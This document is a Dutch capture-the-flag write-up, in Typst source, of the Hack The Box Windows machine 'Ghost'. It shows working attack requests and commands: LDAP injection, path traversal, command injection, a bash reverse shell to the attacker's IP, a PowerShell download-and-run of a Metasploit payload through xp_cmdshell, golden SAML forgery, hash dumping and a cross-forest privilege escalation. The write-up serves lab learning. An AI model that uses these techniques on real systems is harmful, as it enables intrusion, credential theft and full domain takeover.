#import "/template.typ": article

#document(
  "/writeups/ghost.html",
  title: "Ghost",
  date: datetime(year: 2026, month: 11, day: 5),
  keywords: ("windows", "insane"),
)[
  #show: article

  Een _insane_ windows box uit 2024. Geen credentials bij voorbaat gekregen dus
  er moet zelf een foothold gevonden worden. Met `nxc` en null auth kan ik in
  ieder geval domein gegevens ophalen.

  Met `nmap` wordt ook het volgende gevonden:

  - Een http server op poort 80, lijkt standaard IIS te zijn, komt in ieder
    geval een 404 op terug
  - Http server op 8008
    - Een blog/CMS achtige website
  - Https server op 8443
    - In het certificaat staat ook het `core.ghost.htb` subdomein
    - Op de pagina zelf staat ook het `federation.ghost.htb` subdomein
    - Inloggen op core.ghost.htb verloopt via SAML waarbij
      `federation.ghost.htb` de IDP is.
  - Een MSSQL server staat open
  - Verder de standaard ldap/ad spullen

  Daarnaast kom ik met fuzzen ook een extra `intranet.ghost.htb` domein tegen.

  = Ghost.htb

  Rondkijkend op deze pagina lijkt dit om `Ghost@v5.78` te gaan, met testen of
  endpoints open staan of dat er mogelijk een CVE exploit gebruikt kan worden
  vind ik niks. Wel goed om te noteren is dat hier een
  `kathryn.holland@ghost.htb` email staat. Mogelijk dus een username die
  gebruikt kan worden.

  = Intranet.ghost.htb

  Hier kom ik gelijk op een login pagina terecht, simpele check met standaard
  credentials zoals `admin:admin` heeft geen resultaat. Wat wel te zien is dat
  bij een inlog twee parameters gebruikt worden, `ldap-username` en
  `ldap-secret` wat de suggestie werkt dat er via LDAP ingelogd wordt.

  Met `*)(uid=*))(|(uid=*` uit #link(
    "https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/LDAP%20Injection/README.md",
  )[PayloadAllTheThings]. krijg ik een `unknown error`. Dit klinkt goed, hier
  zit waarschijnlijk een LDAP injectie in.

  Als dit ruwe LDAP is en de query er uitziet als
  `(&(username=...)(secret=...))` dan is het misschien mogelijk om wildcards te
  gebruiken. Bijvoorbeeld de volgende query matched elke `secret` waarde.

  ```ldap
  (&(username=kathryn.holland)(secret=*))
  ```

  En inderdaad als ik `*` als secret waarde invul op de login wordt ik ingelogd.
  Eenmaal ingelogd krijg ik een forum te zien waar verschillende informatie uit
  gehaald kan worden:

  - Er is een migratie van bitbucket naar gitea
    - `bitbucket.ghost.htb` bestaat niet
    - `gitea.ghost.htb` wel!
    - Credentials voor `gitea.ghost.htb` zijn: `gitea_temp_principal` met het
      secret voor intranet
      - Dit is mogelijk te fuzzen met `*`?
  - Daarnaast is er een lijst met users die voor volgende enumeratie gebruikt
    kan worden.

  == Fuzzen gitea credentials

  Door langzaam alle karakters langs te gaan krijgen ik uiteindelijk de volle
  secret te pakken `SZRR8KPC3Z6ONLQF`.

  #quote[
    In principe hier een call gemaakt met `a*`, daarna met `b*` en als een
    karakter een match had die gebruikt voor de volgende fuzz.
  ]

  Tijdens het fuzzen viel wel op dat casing niks uitmaakte. Met uppercase kan ik
  niet inloggen op gitea maar met lowercase wel. Het wachtwoord voor gitea moet
  dus `szrr8kpc3z6onlqf` zijn.

  = Gitea.ghost.htb

  Op de gitea instantie (_credentials: `gitea_temp_principal:szrr8kpc3z6onlqf`_)
  zijn twee repositories te vinden:

  - ghost-dev/blog
  - ghost-dev/intranet

  == Blog repository

  In de readme valt het volgende op:

  - Api key voor ghost: `a5af628828958c976a3b6cc81a`
  - Ghost is aangepast met een custom `posts-public.js` file.
  - In de `dockerfile` wordt `659cdeec9cd6330001baefbf` naar
    `/var/lib/ghost/extra/important` geschreven

  In de extra `posts-public.js` lijkt een LFI te zitten op regel 113. Het
  `browse` endpoint heeft een `?extra` query parameter die direct geïnjecteerd
  wordt op `fs.readFileSync("/var/lib/ghost/extra" + extra)`

  Als laatste zie ik in de dockercompose dat er een `DEV_INTRANET_KEY` aanwezig
  is in het environment.

  == Intranet repository

  Hier zit command injectie in de API, `/src/api/dev/scan.rs` verwacht JSON met
  daarin een URL. Dit wordt rechtstreeks in een bash command gestopt.

  ```rust
  #[post("/scan", format = "json", data = "<data>")]
  pub fn scan(_guard: DevGuard, data: Json<ScanRequest>) -> Json<ScanResponse> {
      // currently intranet_url_check is not implemented,
      // but the route exists for future compatibility with the blog
      let result = Command::new("bash")
          .arg("-c")
          .arg(format!("intranet_url_check {}", data.url))
          .output();
  ```

  Gevalideerd met `POST /api-dev/scan` maar krijg een unauthorized. Ik heb de
  keys geprobeerd vanuit de blog repo maar geen succes. In code lijkt dit te
  verwijzen naar een `X-DEV-INTRANET-KEY` en de code volgend lijkt deze
  uitgelezen te worden in de dockercompose uit `backend/.env`.

  == Aanval

  Ik heb denk ik alle info, met de LFI op de blog lees ik `/proc/self/environ`
  uit, hiermee heb ik een `DEV_INTRANET_KEY` die gebruikt kan worden voor
  command execution op de intranet pagina.

  Volgende request is de LFI:

  ```http
  GET /ghost/api/content/posts/?key=a5af628828958c976a3b6cc81a&extra=../../../../../../../../proc/self/environ HTTP/1.1
  Host: ghost.htb:8008
  ```

  De output:

  ```env
  DEV_INTRANET_KEY=!@yqr!X2kxmQ.@Xe
  database__connection__filename=content/data/ghost.db
  database__client=sqlite3
  ```

  #quote[Note to self, de database kan interessant zijn!]

  En de command execution:

  ```http
  POST /api-dev/scan HTTP/1.1
  Host: intranet.ghost.htb:8008
  Content-Type: application/json
  Content-Length: 35
  X-DEV-INTRANET-KEY: !@yqr!X2kxmQ.@Xe

  {"url": "|| whoami"}
  ```

  #quote[`|| ` zodat we de error flow in gaan.]

  Met `|| bash -i >& /dev/tcp/10.10.14.54/9003 0>&1` heb ik nu een revshell te
  pakken. Met deze revshell kan ik de omgeving verder bekijken, hier kom ik de
  volgende informatie tegen:

  ```
  LDAP_BIND_DN=CN=Intranet Principal,CN=Users,DC=ghost,DC=htb
  LDAP_HOST=ldap://windows-host:389
  LDAP_BIND_PASSWORD=He!KA9oKVT3rL99j
  ```

  Verder staat er een SSH config in `/root/.ssh`, hier staat het volgende in:

  ```
  Host *
    ControlMaster auto
    ControlPath ~/.ssh/controlmaster/%r@%h:%p
    ControlPersist yes
  ```

  In het kort betekend dit dat eenmaal verbonden via SSH dan blijft de connectie
  "open" op de achtergrond. De `~/.ssh/controlmaster/` folder bevat 1 bestand:
  `florence.ramirez@ghost.htb@dev-workstation:2`.

  En als ik SSH gebruik om te verbinden als `florence.ramirez` dan wordt dit
  netjes hergebruikt en heb ik SSH toegang.

  ```bash
  ssh -l 'florence.ramirez@ghost.htb' dev-workstation
  ```

  Dit lijkt om de `ghost` machine te gaan en is nog steeds een docker omgeving.
  In `printenv` staat wel `KRB5CCNAME=FILE:/tmp/krb5cc_50`. Mogelijk een tweede
  authenticatie mogelijkheid?

  = AD

  Met de gevonden LDAP credentials (`intranet_principal:He!KA9oKVT3rL99j`) heb
  ik eerst bloodhound gedraaid om een beter overzicht van deze omgeving te
  krijgen:

  ```bash
  bloodhound-python -c All \
      -u 'intranet_principal' -p 'He!KA9oKVT3rL99j' \
      -d ghost.htb -dc dc01.ghost.htb \
      --dns-tcp -ns 10.129.231.105
  ```

  #quote[
    Hier kwam wel de warning:
    `Could not resolve: linux-dev-ws01.ghost.htb: The DNS query name does not exist: linux-dev-ws01.ghost.htb.`
    langs.
  ]

  Kijkend naar de rechten van `intranet_principal` zie ik niks dat verder uit te
  buiten is maar eerder ook een `krb5cc_50` bestand in de temp folder gevonden.
  Als ik deze download en gebruik om in te loggen als `florence.ramirez` dan
  werkt dit. Krb5Cache is dus valide.

  Florence heeft rechten om DNS records toe te voegen wat interessant is want
  eerder kwam ik een post tegen dat er vroegen een `bitbucket.ghost.htb` domein
  was. Met `responder` is te kijken of er nog request naar dit oude, niet meer
  bestaande, domein gaan.

  ```bash
    # Voeg een DNS record toe voor bitbucket die naar mij verwijst
    bloodyad -d ghost.htb --dc-ip 10.129.231.105 \
        -k ccache=florence.ramirez.ccache \
        -H dc01.ghost.htb add dnsRecord \
        bitbucket 10.10.14.54
  ```

  En met responder heb ik nu een hit! Voor de `justin.bradley` gebruiker en met
  hashcat is deze te kraken naar `Qwertyuiop1234$$`. Hiermee kan ik ook inloggen
  en heb ik de user-flag te pakken.

  = Forests

  In bloodhound output is ook te zien dat hier twee forests zijn met een
  `CrossForestTrust`, dus een admin in `corp.ghost.htb` is dat ook in
  `ghost.htb`. Nu lijkt er alleen vrij weinig te zitten in de `corp.ghost`
  domain controller, enkel de volgende gebruikers:

  - `Administrator`
  - `Guest`
  - `krbtgt`

  = PrivEsc

  Justin heeft permissies om het `GMSA` wachtwoord van de `adfs_gmsa$` te lezen.
  Dit kan vrij snel met nxc:

  ```bash
  nxc ldap ghost.htb -u 'justin.bradley' -p 'Qwertyuiop1234$$' --gmsa
  # NTLM: '48d391a3e1a9f83334f9e4b4cfdc5e42
  ```

  De hash krijg ik niet gekraakt met hashcat maar dit kunnen we wel met PTH
  gebruiken om in te loggen als de `adfs_gmsa` gebruiker. Dit is een speciaal
  service account dat gebruikt wordt voor _active directory federation
  services_, of het signen van SAML requests.

  Helemaal in het begin kwam ik al een webpagina tegen op `federation.ghost.htb`
  waar een SAML login zat dus mogelijk dat ik met deze toegang zelf een request
  kan signen om op die manier toegang te krijgen tot `federation.ghost.htb`.
  Hier onderzoek naar gedaan en dit heet een _golden saml_ aanval. Om dit uit te
  voeren heb ik het volgende gedaan:

  In de winrm sessie van `afds_gmsa$`:

  ```powershell
  # Geupload op de adfs_gmsa$ in een winrm sessie
  .\ADFSDump.exe
  ```

  #quote[
    ADFSDump is een tool van mandiant,
    #link("https://github.com/mandiant/ADFSDump")[Github link]
  ]

  De output hiervan opgeschoond op mijn eigen machine:

  ```bash
  # Output van AFSDump gebruikt om een key/token te genereren
  echo 'FA-DB-3A-<SNIP>' | tr -d '-' | xxd -r -p > private_key.bin
  echo '8D-AC-A4-<SNIP>' | tr -d '-' | xxd -r -p > private_key2.bin

  # Bevat de hele base64 signed key
  wl-paste | base64 -d > token.bin
  ```

  Daarna via docker #link("https://github.com/mandiant/ADFSpoof")[ADFSpoof.py]
  gedraaid:

  ```bash
  docker run -v ./:/app/ b7e... \
      python /app/ADFSpoof.py \
      -b token.bin private_key2.bin \
      -s federation.ghost.htb saml2 \
      --endpoint https://core.ghost.htb:8443/adfs/saml/postResponse \
      --nameid 'administrator' \
      --nameidformat urn:oasis:names:tc:SAML:2.0:cm:bearer \
      --rpidentifier https://core.ghost.htb:8443 \
      --assertions '<Attribute Name="http://schemas.xmlsoap.org/ws/2005/05/identity/claims/upn"><AttributeValue>administrator@ghost.htb</AttributeValue></Attribute><Attribute Name="http://schemas.xmlsoap.org/claims/CommonName"><AttributeValue>administrator</AttributeValue></Attribute>'
  ```

  #quote[
    Voor het uitzoeken wat de precieze waardes zijn voor `afdspoof` heb ik
    gekeken naar een valide certificaat voor een inlog die ik al had. Daarna
    langzaam alles gematcht totdat het klopte.
  ]

  Uit adfspoof kwam een groot certificaat die te gebruiken was als de
  `SAMLResponse` waarde bij het inloggen op `federaction.ghost.htb`

  ```http
  POST /adfs/saml/postResponse HTTP/1.1
  Host: core.ghost.htb:8443
  Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
  Referer: https://federation.ghost.htb/
  Content-Type: application/x-www-form-urlencoded
  Content-Length: 6559
  Origin: https://federation.ghost.htb

  SAMLResponse=PHNhbWxwOlJlc3BvbnNlIHhtbG5zOnNhbWxwPSJ1cm...
  ```

  = Core.ghost.htb

  Eenmaal ingelogd met een `administrator` account zie ik een _database debug_
  tool. Snelle check en met `xp_dirtree` kan ik een response krijgen in
  responder als ik mijn eigen ip/share opgeef. Wel een NTLMv2 hash voor de
  DC01\$ gebruiker die niet met hashcat te kraken is.

  Volgende optie, `xp_cmdshell`. Dit staat niet aan en met
  `sp_configure 'show advanced options', '1'` krijg ik een permission denied. Er
  is wel een linked database misschien dat ik daar meer permissies heb.

  ```sql
  EXEC (
      'SELECT * FROM fn_my_permissions(NULL, ''SERVER'');'
  ) AT [PRIMARY]
  ```

  Bovenstaande toont dat ik alleen databases mag inzien.

  ```sql
  exec (
      'SELECT * FROM sys.fn_my_permissions(''sa'', ''LOGIN'')'
  ) AT [PRIMARY]
  ```

  Dit toont dat ik in de primary een impersonate mag doen van `sa`. Wat dus alle
  rechten geeft op de database. Even testen met:

  ```sql
  EXEC ('
      EXECUTE AS LOGIN = ''sa'';
      EXEC sp_configure ''show advanced options'', 1; RECONFIGURE;
      EXEC sp_configure ''xp_cmdshell'', 1; RECONFIGURE;
      EXEC xp_cmdshell ''whoami'';
  ') AT [PRIMARY];
  ```

  En ik heb command execution! Tijd om te enumereren en een MetaSploit payload
  gebruiken voor shell toegang.

  ```sql
  EXEC ('
      EXECUTE AS LOGIN = ''sa'';
      EXEC xp_cmdshell ''powershell -nop -w hidden -c "iwr http://10.10.14.54:8000/pl.exe -outfile C:/Users/Public/Downloads/pl2.exe"'';
      EXEC xp_cmdshell ''powershell -nop -w hidden -c "C:/Users/Public/Downloads/pl2.exe"'';
  ') AT [PRIMARY];
  ```

  = Root

  Met msfconsole is het halen van system niet meer dan een `getsystem`. Nu kan
  ik een `lsa_dump_sam`, `lsa_dump_secrets`, en een `hashdump` doen om meer data
  te verkrijgen. Vanuit LSA krijgen we de NTLM hash voor de lokale administrator
  account maar dat is niet de admin in AD. Met `hashdump` krijgen ik wel een
  NTLM hash die ik in _pass the hash_ kan gebruiken.

  ```
  meterpreter > hashdump
  Administrator:500:aad3...:4151...:::
  Guest:501:aad3...:31d6....:::
  krbtgt:502:aad3....:69eb....:::
  PRIMARY$:1000:aad3...:27f9...:::
  GHOST$:1103:aad3...:3511...:::
  ```

  Maar hiermee alleen admin in `corp.ghost.htb`, niet in `ghost.htb`. Gelukkig
  is er een `netexec` module die veel al doet:

  ```bash
  nxc ldap corp.ghost.htb \
    -u 'Administrator' -H '41515af3ada195029708a53d941ab751' \
    -M raisechild \
    -o ETYPE=aes256
  ```

  Hier krijg ik een `ccache` terug met daarin de credentials voor de
  Administrator in het `ghost.htb` domein. Met deze credentials kan ik ook
  gelijk een ntds dump maken:

  ```bash
  export KRB5CCNAME=Administrator.ccache
  nxc smb ghost.htb --use-kcache --ntds
  ```

  Nu is het alleen nog een _PTH_ voor de Administrator en ik kan bij de root
  vlag.
]
